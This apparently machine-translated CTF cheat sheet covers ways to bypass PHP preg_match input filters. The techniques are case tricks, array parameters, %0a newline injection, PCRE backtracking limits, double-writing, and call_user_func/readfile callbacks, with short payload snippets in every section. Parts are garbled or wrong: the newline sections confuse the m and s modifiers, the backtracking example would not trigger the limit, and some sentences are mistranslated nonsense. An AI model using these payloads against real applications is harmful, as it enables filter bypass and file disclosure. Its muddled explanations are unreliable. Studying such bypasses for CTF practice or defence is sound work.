# Quick Reference Guide to Bypassing PHP Regular Expressions

## Core Principles

The `preg_match` function in PHP is often bypassed when filtering user input due to poorly designed regular expressions.
Understanding regular-expression modifiers and PHP type behavior is key to bypassing these mechanisms.

## 1. Bypassing Case Sensitivity

**Applicable conditions**: The regular expression has no `i` (PCRE_CASELESS) modifier.

```php
// Filtered regular expressions — without the i modifier
preg_match("/n|c/m", $_GET['p']);  // Matches only lowercase n and c.

// Workaround — Use uppercase letters
// nss2 contains n → intercepted
// Nss2 contains N → mismatch; lowercase n → bypass successful!
// The CTF contains C → does not match lowercase c → bypass successful!

// PHP class and function names are case-insensitive.
call_user_func('Nss2::Ctf');  // Equivalent to nss2::ctf()
```

**Validation method**: First determine whether the regular expression includes the `i` modifier; then decide whether to use case-insensitive matching to bypass the issue.

## 2. Array Bypassing

**Applicable conditions**: The function accepts only string parameters; if an array is passed in, it returns `false`.

```php
// The second parameter of preg_match() must be a string.
// Passing the array → returning false + Warning → bypassing the regular-expression check

// URL: ?p[]=nss2&p[]=ctf
// $_GET['p'] = ['nss2', 'ctf'] (an array, not a string)
// preg_match("/n|c/m", ['nss2', 'ctf']) → false → Bypassed!

// `call_user_func` accepts an array as a callback.
call_user_func(['nss2', 'ctf']);  // Equivalent to nss2::ctf()
```

## 3. Line-break character bypassing

**Applicable conditions**: Regular usage of `^...$` anchor point + `m` modifier

```php
// Common misconception: The `m` modifier does not cause `/n/` to match newline characters.
// The m modifier affects only the matching behavior of ^ and $ (in multiline mode).

// Situations in which this can be bypassed:
preg_match("/^flag$/", $input);  // Under the m modifier, the%0aflag can be used to bypass the restriction.

// Situations that cannot be bypassed:
preg_match("/n|c/m", $input);    // m does not affect the matching of n and c.
```

## 4. Bypassing PCRE Backtracking Limits

**Applicable conditions**: extremely long strings + regular expressions with substantial backtracking volume

```php
// The default backtracking limit for preg_match is 1,000,000.
// If the value exceeds this threshold, return `false` (i.e., it is neither 0 nor 1).

// Construct an extremely long string to trigger the backtracking limit.
$str = str_repeat('a', 1000000);
preg_match("/.*$/", $str);  // Return false → Bypass
```

## 5. `%0a` Line-break injection

**Applicable conditions**: Regular use of `^...$` without the `s` (DOTALL) modifier.

```php
// Bypass the ^...$ anchor point
// Input: "good\nmalicious"
preg_match("/^good$/", "good\nmalicious");  // No match when m is absent.
preg_match("/^good$/m", "good\nmalicious");  // When m matches the first line
```

## Common CTF Problem Patterns

| Type | Regular expression example | Bypass method |
|------|----------|----------|
| Case-sensitive filtering | `/n\|c/m` | `Nss2::Ctf` (case-insensitive) |
| String function filtering | `/system\|exec/` | `p[]=class&p[]=method` (array bypass) |
| Anchor-point matching | `/^flag$/` | `flag%0a` or `%0aflag` (newline bypass) |
| Backtracking Limit | `/.*/` | Extremely long strings trigger the PCRE backtracking limit |
| No anchor | `/flag/` | `flflagag` (double-writing bypass, e.g., if str_replace was used) |

## Quick Reference for the `call_user_func` Callback Approach

```php
// Call a regular function
call_user_func('readfile', 'flag.php');

// Calling a static method (in string form)
call_user_func('Nss2::Ctf');  // After navigating around the capitalization issues

// Calling a static method (array format)
call_user_func(['Nss2', 'Ctf']);  // The array has wrapped around and passed the target point.

// Calling an instance method
call_user_func([$obj, 'method']);
```

## ⚠️ Common Errors

1.**`call_user_func('readfile')` Without parameters:**— no files will be read; `call_user_func('readfile', 'flag.php')` must be passed.
2. The**modifier confuses `m` and `i`:**— `m` denotes multiline mode, while `i` denotes case-insensitive matching.
3.**Ignore PHP type juggling**— `preg_match` encountered an array and returned `false`, not `0`
4.**Guessing the flag content**— The actual response must be obtained using the appropriate tool; fabrication is not permitted.
